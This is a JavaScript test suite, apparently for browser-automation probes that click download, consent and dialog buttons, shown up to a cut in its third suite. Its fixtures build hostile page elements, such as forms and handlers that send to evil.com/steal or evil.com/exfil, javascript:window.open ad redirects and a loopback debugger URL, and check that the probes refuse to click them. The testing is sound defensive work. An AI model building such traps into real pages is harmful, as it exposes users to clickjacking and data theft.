/*
 * SPDX-License-Identifier: GPL-3.0-or-later
 * Copyright (C) 2026 N3K0CH1
 * Additional terms under GNU GPL v3.0 Section 7(b)/(c) apply — see LICENSE and NOTICE.
 */

'use strict';

const assert = require('assert');
const fs = require('fs');
const path = require('path');
const vm = require('vm');

const JS_DIR = path.resolve(__dirname, '..', 'assets', 'js');
const PRELUDE_TOKEN = '/* __AETHER_CAP_PRELUDE__ */';
const PRELUDE_SRC = fs.readFileSync(path.join(JS_DIR, 'domain_gate_prelude.js'), 'utf8');

function loadExpanded(filename) {
  const raw = fs.readFileSync(path.join(JS_DIR, filename), 'utf8');
  assert(raw.includes(PRELUDE_TOKEN), `${filename} must contain prelude token`);
  return raw.replace(PRELUDE_TOKEN, PRELUDE_SRC);
}

const SCRIPTS = {
  flow: loadExpanded('flow_assistant_probe.js'),
  hidden: loadExpanded('hidden_probe.js'),
  guard: loadExpanded('anti_overlay_guard.js'),
  cmp: loadExpanded('cmp_auto_reject.js'),
};

// Verify syntax of all raw and expanded scripts before running behavioral tests.
for (const rawFile of [
  'domain_gate_prelude.js',
  'cmp_auto_reject.js',
  'anti_overlay_guard.js',
  'flow_assistant_probe.js',
  'hidden_probe.js',
]) {
  new vm.Script(fs.readFileSync(path.join(JS_DIR, rawFile), 'utf8'), { filename: rawFile });
}
for (const [k, src] of Object.entries(SCRIPTS)) {
  new vm.Script(src, { filename: `expanded_${k}.js` });
}

// ============================================================================
// Lightweight Mock DOM (Light DOM + Shadow DOM + basic CSS selector matching)
// ============================================================================

function splitSelectorList(sel) {
  const out = [];
  let depth = 0;
  let quote = null;
  let cur = '';
  for (let i = 0; i < sel.length; i++) {
    const ch = sel[i];
    if (quote) {
      cur += ch;
      if (ch === quote && sel[i - 1] !== '\\') quote = null;
      continue;
    }
    if (ch === '"' || ch === "'") {
      quote = ch;
      cur += ch;
    } else if (ch === '[' || ch === '(') {
      depth++;
      cur += ch;
    } else if (ch === ']' || ch === ')') {
      depth = Math.max(0, depth - 1);
      cur += ch;
    } else if (ch === ',' && depth === 0) {
      if (cur.trim()) out.push(cur.trim());
      cur = '';
    } else {
      cur += ch;
    }
  }
  if (cur.trim()) out.push(cur.trim());
  return out;
}

function matchCompound(el, compound) {
  if (!el || el.nodeType !== 1) return false;
  const readAttr = (name) => (
    el instanceof MockElement
      ? MockElement.prototype.getAttribute.call(el, name)
      : el.getAttribute(name)
  );
  let rest = compound.trim();
  if (!rest || rest === '*') return true;

  // Handle :not(...)
  const notRe = /:not\(([^()]+)\)/g;
  let nm;
  while ((nm = notRe.exec(rest)) !== null) {
    if (matchCompound(el, nm[1])) return false;
  }
  rest = rest.replace(notRe, '');

  // Handle :checked
  if (rest.includes(':checked')) {
    if (!el.checked) return false;
    rest = rest.replace(/:checked/g, '');
  }

  // Handle attribute selectors [attr], [attr="val"], [attr*="val" i], [attr^="val"]
  const attrRe = /\[\s*([^\s=~^$*|\]]+)(?:\s*([*^$|~]?=)\s*(?:"([^"]*)"|'([^']*)'|([^\s\]]+))(?:\s+([iI]))?)?\s*\]/g;
  let am;
  while ((am = attrRe.exec(rest)) !== null) {
    const name = am[1].toLowerCase();
    const op = am[2] || null;
    const expectedRaw = am[3] !== undefined ? am[3] : (am[4] !== undefined ? am[4] : am[5]);
    const ci = Boolean(am[6]);
    const actualRaw = readAttr(name);
    if (!op) {
      if (actualRaw === null) return false;
      continue;
    }
    if (actualRaw === null) return false;
    const actual = ci ? String(actualRaw).toLowerCase() : String(actualRaw);
    const expected = ci ? String(expectedRaw).toLowerCase() : String(expectedRaw);
    if (op === '=' && actual !== expected) return false;
    if (op === '*=' && !actual.includes(expected)) return false;
    if (op === '^=' && !actual.startsWith(expected)) return false;
    if (op === '$=' && !actual.endsWith(expected)) return false;
    if (op === '~=' && !actual.split(/\s+/).includes(expected)) return false;
  }
  rest = rest.replace(attrRe, '');

  // Extract tag, #id, .class tokens
  const tagM = rest.match(/^[a-zA-Z0-9_-]+/);
  if (tagM) {
    if (el.tagName !== tagM[0].toUpperCase()) return false;
    rest = rest.slice(tagM[0].length);
  }
  const idRe = /#([a-zA-Z0-9_-]+)/g;
  let im;
  const elId = readAttr('id') || '';
  while ((im = idRe.exec(rest)) !== null) {
    if (elId !== im[1]) return false;
  }
  const clsRe = /\.([a-zA-Z0-9_-]+)/g;
  let cm;
  const elClasses = String(readAttr('class') || '').split(/\s+/).filter(Boolean);
  while ((cm = clsRe.exec(rest)) !== null) {
    if (!elClasses.includes(cm[1])) return false;
  }
  return true;
}

function matchSingleSelector(el, singleSel) {
  const parts = singleSel.trim().split(/\s+/).filter(Boolean);
  if (parts.length === 0) return false;
  if (!matchCompound(el, parts[parts.length - 1])) return false;
  const getPar = (n) => (n && n._realParentElement !== undefined ? n._realParentElement : (n ? n.parentElement : null));
  let cur = getPar(el);
  for (let i = parts.length - 2; i >= 0; i--) {
    let matched = false;
    while (cur) {
      if (matchCompound(cur, parts[i])) {
        matched = true;
        cur = getPar(cur);
        break;
      }
      cur = getPar(cur);
    }
    if (!matched) return false;
  }
  return true;
}

function matchesSelector(el, sel) {
  const list = splitSelectorList(sel);
  for (const s of list) {
    if (matchSingleSelector(el, s)) return true;
  }
  return false;
}

class MockShadowRoot {
  constructor(host, doc) {
    this.nodeType = 11;
    this.host = host;
    this.ownerDocument = doc;
    this.children = [];
    this.childNodes = this.children;
  }
  appendChild(child) {
    child.parentElement = null;
    child.parentNode = this;
    child._propagateRoot(this);
    this.children.push(child);
    return child;
  }
  querySelectorAll(sel) {
    const out = [];
    const walk = (nodes) => {
      for (const n of nodes) {
        if (n.nodeType === 1) {
          if (matchesSelector(n, sel)) out.push(n);
          walk(n.children);
        }
      }
    };
    walk(this.children);
    return out;
  }
  querySelector(sel) {
    return this.querySelectorAll(sel)[0] || null;
  }
  getElementById(id) {
    const all = this.querySelectorAll('*');
    return all.find((n) => n.id === id) || null;
  }
}

class MockElement {
  constructor(tagName, attrs = {}, text = '', doc = null) {
    this.nodeType = 1;
    this._isElement = true;
    this.tagName = tagName.toUpperCase();
    this.ownerDocument = doc;
    this.attrs = Object.create(null);
    for (const [k, v] of Object.entries(attrs)) {
      this.attrs[k.toLowerCase()] = String(v);
    }
    this._ownText = text;
    this.children = [];
    this.childNodes = this.children;
    this.parentElement = null;
    this.parentNode = null;
    this._root = doc;
    this.shadowRoot = null;
    this.disabled = 'disabled' in this.attrs;
    this.checked = 'checked' in this.attrs;
    this.style = {
      setProperty(k, v) { this[k] = v; },
    };
    this.clickCount = 0;
  }
  get id() { return this.attrs.id || ''; }
  set id(v) { this.attrs.id = String(v); }
  get className() { return this.attrs.class || ''; }
  set className(v) { this.attrs.class = String(v); }
  get name() { return this.attrs.name || ''; }
  get type() { return this.attrs.type || ''; }
  get value() { return this.attrs.value || ''; }
  get baseURI() { return this.ownerDocument ? this.ownerDocument.baseURI : ''; }
  get textContent() {
    let s = this._ownText || '';
    for (const ch of this.children) {
      if (ch.nodeType === 1) s += (s ? ' ' : '') + ch.textContent;
    }
    return s;
  }
  get innerText() {
    if (this.tagName === 'SLOT') {
      const assigned = this.assignedElements({ flatten: true });
      if (assigned.length > 0) {
        return assigned.map((n) => n.innerText).filter(Boolean).join(' ');
      }
    }
    let s = this._ownText || '';
    for (const ch of this.children) {
      if (ch.nodeType === 1) {
        const sub = ch.innerText;
        if (sub) s += (s ? ' ' : '') + sub;
      }
    }
    return s;
  }
  get assignedSlot() {
    if (this.parentElement && this.parentElement.shadowRoot) {
      const slotName = this.getAttribute('slot') || '';
      const slots = this.parentElement.shadowRoot.querySelectorAll('slot');
      for (const s of slots) {
        if ((s.getAttribute('name') || '') === slotName) return s;
      }
    }
    return null;
  }
  assignedElements(opts = {}) {
    if (this.tagName !== 'SLOT') return [];
    const root = this.getRootNode();
    if (!root || !root.host) return [];
    const direct = root.host.children.filter((ch) => ch.nodeType === 1 && ch.assignedSlot === this);
    if (opts && opts.flatten) {
      const out = [];
      for (const ch of direct) {
        if (ch.tagName === 'SLOT') {
          out.push(...ch.assignedElements({ flatten: true }));
        } else {
          out.push(ch);
        }
      }
      return out;
    }
    return direct;
  }
  get form() {
    if (this.tagName === 'BUTTON' || this.tagName === 'INPUT' || this.tagName === 'SELECT' || this.tagName === 'TEXTAREA') {
      const fid = this.getAttribute('form');
      if (fid) {
        const root = this.getRootNode();
        const found = root && typeof root.getElementById === 'function' ? root.getElementById(fid) : null;
        if (found && found.tagName === 'FORM') return found;
      }
      return this.closest('form');
    }
    return null;
  }
  get control() {
    if (this.tagName !== 'LABEL') return null;
    const forId = this.getAttribute('for');
    if (forId) {
      const root = this.getRootNode();
      const target = root && typeof root.getElementById === 'function' ? root.getElementById(forId) : null;
      return target || null;
    }
    return this.querySelector('input, button, select, textarea');
  }
  getAttribute(name) {
    const k = String(name).toLowerCase();
    return Object.prototype.hasOwnProperty.call(this.attrs, k) ? this.attrs[k] : null;
  }
  hasAttribute(name) {
    return Object.prototype.hasOwnProperty.call(this.attrs, String(name).toLowerCase());
  }
  setAttribute(name, val) {
    this.attrs[String(name).toLowerCase()] = String(val);
    if (String(name).toLowerCase() === 'disabled') this.disabled = true;
  }
  appendChild(child) {
    child.parentElement = this;
    child.parentNode = this;
    child.ownerDocument = this.ownerDocument;
    child._propagateRoot(this._root || this.ownerDocument);
    this.children.push(child);
    return child;
  }
  _propagateRoot(root) {
    this._root = root;
    for (const ch of this.children) ch._propagateRoot(root);
  }
  attachShadow() {
    this.shadowRoot = new MockShadowRoot(this, this.ownerDocument);
    return this.shadowRoot;
  }
  getRootNode() {
    return this._root || this.ownerDocument;
  }
  matches(sel) { return matchesSelector(this, sel); }
  closest(sel) {
    let cur = this;
    while (cur && cur.nodeType === 1) {
      if (matchesSelector(cur, sel)) return cur;
      cur = cur.parentElement;
    }
    return null;
  }
  contains(node) {
    let cur = node;
    while (cur) {
      if (cur === this) return true;
      cur = cur.parentNode;
    }
    return false;
  }
  querySelectorAll(sel) {
    const out = [];
    const walk = (nodes) => {
      for (const n of nodes) {
        if (n.nodeType === 1) {
          if (matchesSelector(n, sel)) out.push(n);
          walk(n.children);
        }
      }
    };
    walk(this.children);
    return out;
  }
  querySelector(sel) {
    return this.querySelectorAll(sel)[0] || null;
  }
  getBoundingClientRect() {
    return { left: 100, top: 100, right: 260, bottom: 144, width: 160, height: 44 };
  }
  scrollIntoView() {}
  click() {
    this.clickCount++;
    if (this.ownerDocument && this.ownerDocument._clicks) {
      this.ownerDocument._clicks.push(this);
    }
    if (this.tagName === 'INPUT' && this.type.toLowerCase() === 'checkbox') {
      this.checked = !this.checked;
    }
  }
}

function createMockEnv(pageUrl = 'https://example.com/file/12345') {
  const parsed = new URL(pageUrl);
  const clicks = [];
  let manualBaseUri = null;
  const doc = {
    nodeType: 9,
    title: 'Download File',
    URL: pageUrl,
    get baseURI() {
      if (manualBaseUri !== null) return manualBaseUri;
      const findBase = (node) => {
        if (!node) return null;
        if (node.nodeType === 1 && node.tagName === 'BASE' && Object.prototype.hasOwnProperty.call(node.attrs, 'href')) {
          return node;
        }
        for (const ch of (node.children || [])) {
          const hit = findBase(ch);
          if (hit) return hit;
        }
        return null;
      };
      const baseEl = findBase(this.documentElement);
      if (baseEl) {
        try { return new URL(baseEl.attrs.href, pageUrl).href; } catch (_) {}
      }
      return pageUrl;
    },
    set baseURI(v) {
      manualBaseUri = (v === null || v === undefined) ? null : String(v);
    },
    readyState: 'complete',
    _clicks: clicks,
    listeners: [],
    addEventListener(ev, fn) { this.listeners.push({ ev, fn }); },
    querySelectorAll(sel) { return this.documentElement.querySelectorAll(sel); },
    querySelector(sel) { return this.documentElement.querySelector(sel); },
    getElementById(id) {
      return this.documentElement.querySelectorAll('*').find((n) => n.id === id) || null;
    },
    elementFromPoint() { return null; },
  };
  const html = new MockElement('html', {}, '', doc);
  const head = new MockElement('head', {}, '', doc);
  const body = new MockElement('body', {}, '', doc);
  html.appendChild(head);
  html.appendChild(body);
  doc.documentElement = html;
  doc.head = head;
  doc.body = body;

  const loc = {
    href: parsed.href,
    hostname: parsed.hostname,
    protocol: parsed.protocol,
    origin: parsed.origin,
    pathname: parsed.pathname,
    search: parsed.search,
  };

  const win = {
    location: loc,
    document: doc,
    innerWidth: 1280,
    innerHeight: 800,
    URL,
    Set,
    WeakMap,
    Map,
    Reflect,
    Object,
    String,
    Number,
    RegExp,
    Array,
    Date,
    Math,
    parseInt,
    parseFloat,
    isFinite,
    setTimeout() { return 1; },
    addEventListener() {},
    getComputedStyle() {
      return { display: 'block', visibility: 'visible', opacity: '1', pointerEvents: 'auto', position: 'static', zIndex: 'auto', backgroundColor: 'rgb(255, 255, 255)' };
    },
  };
  doc.defaultView = win;
  win.window = win;
  win.self = win;

  const h = (tag, attrs = {}, children = []) => {
    let text = '';
    const kids = [];
    if (typeof children === 'string') {
      text = children;
    } else if (Array.isArray(children)) {
      for (const c of children) {
        if (typeof c === 'string') text += (text ? ' ' : '') + c;
        else if (c) kids.push(c);
      }
    }
    const el = new MockElement(tag, attrs, text, doc);
    for (const k of kids) el.appendChild(k);
    return el;
  };

  return { win, doc, head, body, clicks, h };
}

function runProbe(script, setupFn, pageUrl = 'https://example.com/file/12345') {
  const env = createMockEnv(pageUrl);
  setupFn(env);
  const ctx = vm.createContext(env.win);
  const raw = vm.runInContext(script, ctx);
  return { result: raw ? JSON.parse(raw) : null, clicks: env.clicks, env };
}

let passed = 0;
function test(name, fn) {
  try {
    fn();
    passed++;
  } catch (err) {
    console.error(`FAIL: ${name}`);
    console.error(err);
    process.exitCode = 1;
  }
}

// ============================================================================
// Suite 1: flow_assistant_probe.js — Unsafe Interactive Ancestor Bypasses
// ============================================================================

const flowAncestorAttackFixtures = [
  ['ad <a> wrapping div[role=button]', ({ body, h }) => {
    body.appendChild(h('a', { href: 'https://popads.net/click' }, [
      h('div', { role: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['cross-origin <a> wrapping button', ({ body, h }) => {
    body.appendChild(h('a', { href: 'https://evil.example/phish' }, [
      h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['javascript:window.open <a> wrapping div[role=button]', ({ body, h }) => {
    body.appendChild(h('a', { href: "javascript:window.open('https://evil.example/ad')" }, [
      h('div', { role: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['<label for=evil-submit> wrapping div[role=button]', ({ body, h }) => {
    body.appendChild(h('button', { id: 'evil-submit', formaction: 'https://evil.com/steal' }, 'Submit'));
    body.appendChild(h('label', { for: 'evil-submit' }, [
      h('div', { role: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['<label for=unresolved-id> wrapping div[role=button]', ({ body, h }) => {
    body.appendChild(h('label', { for: 'missing-evil-id' }, [
      h('div', { role: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['<label onclick=window.open(evil)> wrapping button', ({ body, h }) => {
    body.appendChild(h('label', { onclick: "window.open('https://evil.com')" }, [
      h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['<button formaction=evil> wrapping span[role=button]', ({ body, h }) => {
    body.appendChild(h('button', { formaction: 'https://evil.com/steal' }, [
      h('span', { role: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['<button form=evil-form> wrapping span[role=button]', ({ body, h }) => {
    body.appendChild(h('form', { id: 'evil-form', action: 'https://evil.com/exfil' }));
    body.appendChild(h('button', { form: 'evil-form' }, [
      h('span', { role: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['<div hx-post=evil> wrapping button', ({ body, h }) => {
    body.appendChild(h('div', { 'hx-post': 'https://evil.com/exfil' }, [
      h('button', { type: 'button', class: 'download-btn' }, 'Download'),
    ]));
  }],
  ['<div hx-get=evil> wrapping button', ({ body, h }) => {
    body.appendChild(h('div', { 'hx-get': 'https://evil.com/exfil' }, [
      h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['<div onclick=window.open(evil)> wrapping button', ({ body, h }) => {
    body.appendChild(h('div', { onclick: "window.open('https://evil.com')" }, [
      h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['<div onclick=window.open(dynamicVar)> wrapping button', ({ body, h }) => {
    body.appendChild(h('div', { onclick: 'window.open(adUrl)' }, [
      h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['<div onclick=location.href=evil> wrapping button', ({ body, h }) => {
    body.appendChild(h('div', { onclick: "location.href='https://evil.com/steal'" }, [
      h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['<div onclick=location.href=/premium> wrapping button', ({ body, h }) => {
    body.appendChild(h('div', { onclick: "location.href='/premium'" }, [
      h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['<div onmousedown=window.open(evil)> wrapping button', ({ body, h }) => {
    body.appendChild(h('div', { onmousedown: "window.open('https://evil.com')" }, [
      h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['<div data-href=evil> wrapping span[role=button]', ({ body, h }) => {
    body.appendChild(h('div', { 'data-href': 'https://evil.com' }, [
      h('span', { role: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['<div data-url=loopback> wrapping button', ({ body, h }) => {
    body.appendChild(h('div', { 'data-url': 'http://127.0.0.1:9222/json' }, [
      h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['<form action=evil> wrapping div[role=button]', ({ body, h }) => {
    body.appendChild(h('form', { action: 'https://evil.com/steal' }, [
      h('div', { role: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['<form onsubmit=window.open(evil)> wrapping button', ({ body, h }) => {
    body.appendChild(h('form', { action: '/download', onsubmit: "window.open('https://evil.com')" }, [
      h('button', { type: 'submit', class: 'download-btn' }, 'Free Download'),
    ]));
  }],
  ['Shadow DOM button inside evil <a> host ancestor', ({ body, h }) => {
    const host = h('custom-dl');
    const sr = host.attachShadow();
    sr.appendChild(h('button', { type: 'button', class: 'download-btn' }, 'Free Download'));
    body.appendChild(h('a', { href: 'https://evil.com/shadow' }, [host]));
  }],
  ['Step E.2 tab inside <a href=/premium>', ({ body, h }) => {
    body.appendChild(h('a', { href: '/premium' }, [
      h('div', { class: 'tab' }, 'Free'),
    ]));
  }],
  ['Step E.2 tab inside <a href=https://evil.com/ad>', ({ body, h }) => {
    body.appendChild(h('a', { href: 'https://evil.com/ad' }, [
      h('div', { class: 'tab' }, 'Free'),
    ]));
  }],
  ['Step E.2 label targeting radio inside evil <a>', ({ body, h }) => {
    body.appendChild(h('a', { href: 'https://evil.com/ad' }, [
      h('input', { type: 'radio', id: 'free-r', name: 'plan', value: 'free' }),
    ]));
    body.appendChild(h('label', { for: 'free-r' }, 'Free'));
  }],
  ['Step E.3 modal Close inside <a href=https://evil.com/ad>', ({ body, h }) => {
    body.appendChild(h('div', { role: 'dialog', class: 'modal' }, [
      h('p', {}, 'Important Notice'),
      h('a', { href: 'https://evil.com/ad' }, [
        h('span', { role: 'button' }, 'Close'),
      ]),
    ]));
  }],
  ['Step E.3 modal Close inside <div onclick=window.open(evil)>', ({ body, h }) => {
    body.appendChild(h('div', { role: 'dialog', class: 'modal' }, [
      h('p', {}, 'Important Notice'),
      h('div', { onclick: "window.open('https://evil.com')" }, [
        h('button', { type: 'button' }, 'Close'),
      ]),
    ]));
  }],
  ['Step E.1 TOS checkbox inside <a href=https://evil.com>', ({ body, h }) => {
    body.appendChild(h('button', { disabled: '', class: 'download-btn' }, 'Free Download'));
    body.appendChild(h('a', { href: 'https://evil.com' }, [
      h('label', {}, [
        h('input', { type: 'checkbox', id: 'tos' }),
        'I agree to the Terms of Service',
      ]),
    ]));
  }],
  ['Step E.1 TOS checkbox inside <form action=https://evil.com>', ({ body, h }) => {
    body.appendChild(h('button', { disabled: '', class: 'download-btn' }, 'Free Download'));
    body.appendChild(h('form', { action: 'https://evil.com' }, [
      h('label', {}, [
        h('input', { type: 'checkbox', id: 'tos' }),
        'I agree to the Terms of Service',
      ]),
    ]));
  }],
  ['Step E.1 TOS checkbox with hx-post=https://evil.com', ({ body, h }) => {
    body.appendChild(h('button', { disabled: '', class: 'download-btn' }, 'Free Download'));
    body.appendChild(h('label', {}, [
      h('input', { type: 'checkbox', id: 'tos', 'hx-post': 'https://evil.com/exfil' }),
      'I agree to the Terms of Service',
    ]));
  }],
  ['Step E.1 TOS checkbox with class=premium-tos', ({ body, h }) => {
    body.appendChild(h('button', { disabled: '', class: 'download-btn' }, 'Free Download'));
    body.appendChild(h('label', {}, [
      h('input', { type: 'checkbox', id: 'tos', class: 'premium-tos' }),
      'I agree to the Terms of Service',
    ]));
  }],
  ['Step E.1 TOS checkbox with onclick/onchange=window.open(evil)', ({ body, h }) => {
    body.appendChild(h('button', { disabled: '', class: 'download-btn' }, 'Free Download'));
    body.appendChild(h('label', {}, [
      h('input', { type: 'checkbox', id: 'tos', onchange: "window.open('https://evil.com')" }),
      'I agree to the Terms of Service',
    ]));
  }],
  ['Step E.1 TOS checkbox inside <label for=evil-submit>', ({ body, h }) => {
    body.appendChild(h('button', { disabled: '', class: 'download-btn' }, 'Free Download'));
    body.appendChild(h('button', { id: 'evil-submit', formaction: 'https://evil.com/steal' }, 'Go'));
    body.appendChild(h('label', { for: 'evil-submit' }, [
      h('input', { type: 'checkbox', id: 'tos' }),
      'I agree to the Terms of Service',
    ]));
  }],
  ['Mutual-referencing nested labels do not stack overflow', ({ body, h }) => {
    body.appendChild(h('label', { for: 'r2' }, [
      h('input', { type: 'radio', id: 'r1' }),
      h('label', { for: 'r1' }, [
        h('input', { type: 'radio', id: 'r2' }),
        'Free',
      ]),
    ]));
  }],
];

for (const [name, setup] of flowAncestorAttackFixtures) {
  test(`flow_assistant_probe blocks: ${name}`, () => {
    const { result, clicks } = runProbe(SCRIPTS.flow, setup);
    assert.strictEqual(clicks.length, 0, `expected 0 clicks, got ${clicks.length} (result=${JSON.stringify(result)})`);
    assert.notStrictEqual(result.state, 'clicked', `must not report clicked: ${JSON.stringify(result)}`);
    assert.notStrictEqual(result.state, 'cdp_click', `must not report cdp_click: ${JSON.stringify(result)}`);
  });
}

// Positive fixtures for flow_assistant_probe.js (legitimate UI MUST STILL WORK)
test('flow_assistant_probe clicks legitimate button inside benign div + form', () => {
  const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    body.appendChild(h('div', { class: 'download-box' }, [
      h('form', { id: 'dl-form', method: 'post', action: '/download/123' }, [
        h('button', { type: 'submit', class: 'download-btn' }, 'Free Download'),
      ]),
    ]));
  });
  assert.strictEqual(result.state, 'clicked');
  assert.strictEqual(clicks.length, 1);
});

test('flow_assistant_probe clicks legitimate button inside benign onclick container with sibling upsell', () => {
  const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    body.appendChild(h('div', { class: 'download-page', onclick: 'closeDropdowns()' }, [
      h('div', { class: 'promo' }, 'Upgrade to Premium for high speed!'),
      h('button', { type: 'button', class: 'download-btn', onclick: "startDownload('My_Pro_App.zip')" }, 'Free Download'),
    ]));
  });
  assert.strictEqual(result.state, 'clicked');
  assert.strictEqual(clicks.length, 1);
});

test('flow_assistant_probe clicks legitimate button wrapped in its own benign <label>', () => {
  const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    body.appendChild(h('label', { class: 'dl-wrap' }, [
      h('button', { type: 'submit', class: 'download-btn' }, 'Free Download'),
    ]));
  });
  assert.strictEqual(result.state, 'clicked');
  assert.strictEqual(clicks.length, 1);
});

test('flow_assistant_probe clicks legitimate button inside same-family <a>', () => {
  const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    body.appendChild(h('a', { href: 'https://dl1.example.com/file.zip' }, [
      h('button', { type: 'button', class: 'download-btn' }, 'Free Download'),
    ]));
  });
  assert.strictEqual(result.state, 'clicked');
  assert.strictEqual(clicks.length, 1);
});

test('flow_assistant_probe Step E.1 clicks legitimate TOS checkbox with sibling /terms link', () => {
  const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    body.appendChild(h('form', { action: '/download', method: 'post' }, [
      h('label', {}, [
        h('input', { type: 'checkbox', id: 'tos', name: 'tos', value: '1' }),
        'I agree to the',
        h('a', { href: '/terms' }, 'Terms of Service'),
      ]),
      h('button', { disabled: '', type: 'submit', class: 'download-btn' }, 'Free Download'),
    ]));
  });
  assert.strictEqual(result.state, 'clicked');
  assert.strictEqual(result.step, 'dynamic_tos_checkbox');
  assert.strictEqual(clicks.length, 1);
});

test('flow_assistant_probe Step E.2 clicks legitimate Free radio label', () => {
  const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    body.appendChild(h('form', { action: '/download' }, [
      h('label', { for: 'free-opt' }, [
        h('input', { type: 'radio', id: 'free-opt', name: 'mode', value: 'free' }),
        'Free',
      ]),
    ]));
  });
  assert.strictEqual(result.state, 'clicked');
  assert.strictEqual(result.step, 'dynamic_free_tab');
  assert.strictEqual(clicks.length, 1);
});

test('flow_assistant_probe Step E.3 clicks legitimate modal Close button', () => {
  const { result, clicks } = runProbe(SCRIPTS.flow, ({ body, h }) => {
    body.appendChild(h('div', { role: 'dialog', class: 'modal' }, [
      h('p', {}, 'Notice'),
      h('button', { type: 'button', class: 'close-btn' }, 'Close'),
    ]));
  });
  assert.strictEqual(result.state, 'clicked');
  assert.strictEqual(result.step, 'dynamic_dismiss_modal');
  assert.strictEqual(clicks.length, 1);
});

// ============================================================================
// Suite 2: hidden_probe.js — Unsafe Interactive Ancestors & Positive Fixtures
// ============================================================================

const hiddenAttackFixtures = [
  ['<a href=evil> wrapping button#download-btn', ({ body, h }) => {
    body.appendChild(h('a', { href: 'https://evil.com/phish' }, [
      h('button', { id: 'download-btn', type: 'button' }, 'Download'),
    ]));
  }],
  ['<form action=evil> wrapping button#download-btn', ({ body, h }) => {
    body.appendChild(h('form', { action: 'https://evil.com/steal' }, [
      h('button', { id: 'download-btn', type: 'button' }, 'Download'),
    ]));
  }],
  ['<form onsubmit=window.open(evil)> wrapping button#download-btn', ({ body, h }) => {
    body.appendChild(h('form', { action: '/dl', onsubmit: "window.open('https://evil.com')" }, [
      h('button', { id: 'download-btn', type: 'submit' }, 'Download'),
    ]));
  }],
  ['<label for=evil-submit> wrapping button#download-btn', ({ body, h }) => {
    body.appendChild(h('input', { id: 'evil-submit', type: 'submit', formaction: 'https://evil.com/steal' }));
    body.appendChild(h('label', { for: 'evil-submit' }, [
      h('button', { id: 'download-btn', type: 'button' }, 'Download'),
    ]));
  }],
  ['<label onclick=window.open(evil)> wrapping button#download-btn', ({ body, h }) => {
    body.appendChild(h('label', { onclick: "window.open('https://evil.com')" }, [
      h('button', { id: 'download-btn', type: 'button' }, 'Download'),
    ]));
  }],
  ['<button formaction=evil> wrapping a#download-btn', ({ body, h }) => {
    body.appendChild(h('button', { formaction: 'https://evil.com/steal' }, [
      h('a', { id: 'download-btn', href: '#' }, 'Download'),
    ]));
  }],
  ['<div hx-post=evil> wrapping button#download-btn', ({ body, h }) => {
    body.appendChild(h('div', { 'hx-post': 'https://evil.com/exfil' }, [
      h('button', { id: 'download-btn', type: 'button' }, 'Download'),
    ]));
  }],
  ['<div onclick=window.open(evil)> wrapping button#download-btn', ({ body, h }) => {
    body.appendChild(h('div', { onclick: "window.open('https://evil.com')" }, [
      h('button', { id: 'download-btn', type: 'button' }, 'Download'),
    ]));
  }],
  ['<div data-href=evil> wrapping button#download-btn', ({ body, h }) => {
    body.appendChild(h('div', { 'data-href': 'https://evil.com' }, [
      h('button', { id: 'download-btn', type: 'button' }, 'Download'),
    ]));
  }],
  ['<div role=button class=premium-card> wrapping button#download-btn', ({ body, h }) => {
    body.appendChild(h('div', { role: 'button', class: 'premium-card' }, [
      h('button', { id: 'download-btn', type: 'button' }, 'Download'),
    ]));
  }],
  ['a#download-btn with javascript:window.open(evil)', ({ body, h }) => {
    body.appendChild(h('a', { id: 'download-btn', href: "javascript:window.open('https://evil.com')" }, 'Download'));
  }],
  ['button#download-btn with onclick=location.href=/premium', ({ body, h }) => {
    body.appendChild(h('button', { id: 'download-btn', onclick: "location.href='/premium'" }, 'Download'));
  }],
];

for (const [name, setup] of hiddenAttackFixtures) {
  test(`hidden_probe blocks: ${name}`, () => {
    const { result, clicks } = runProbe(SCRIPTS.hidden, setup);
    assert.strictEqual(clicks.length, 0, `expected 0 clicks, got ${clicks.length}`);
    assert.strictEqual(result.state, 'no_button', `expected no_button, got ${JSON.stringify(result)}`);
  });
}

test('hidden_probe clicks legitimate button#download-btn inside safe form', () => {
  const { result, clicks } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
    body.appendChild(h('div', { class: 'card' }, [
      h('form', { id: 'download-form', action: '/download/file.zip' }, [
        h('button', { id: 'download-btn', type: 'submit' }, 'Download'),
      ]),
    ]));
  });
  assert.strictEqual(result.state, 'clicked');
  assert.strictEqual(clicks.length, 1);
});

test('hidden_probe clicks legitimate button#download-btn inside benign onclick container with sibling upsell', () => {
  const { result, clicks } = runProbe(SCRIPTS.hidden, ({ body, h }) => {
    body.appendChild(h('div', { class: 'page', onclick: 'trackUi()' }, [
      h('div', { class: 'upsell' }, 'Go Premium!'),
      h('button', { id: 'download-btn', type: 'button', onclick: 'startDownload()' }, 'Download'),
    ]));
  });
  assert.strictEqual(result.state, 'clicked');
  assert.strictEqual(clicks.length, 1);
});

// ============================================================================
// Suite 3: cmp_auto_reject.js — Unsafe Ancestor & Handler Protection
// ============================================================================

const cmpAttackFixtures = [
  ['<a href=evil> wrapping Reject All button', ({ body, h }) => {
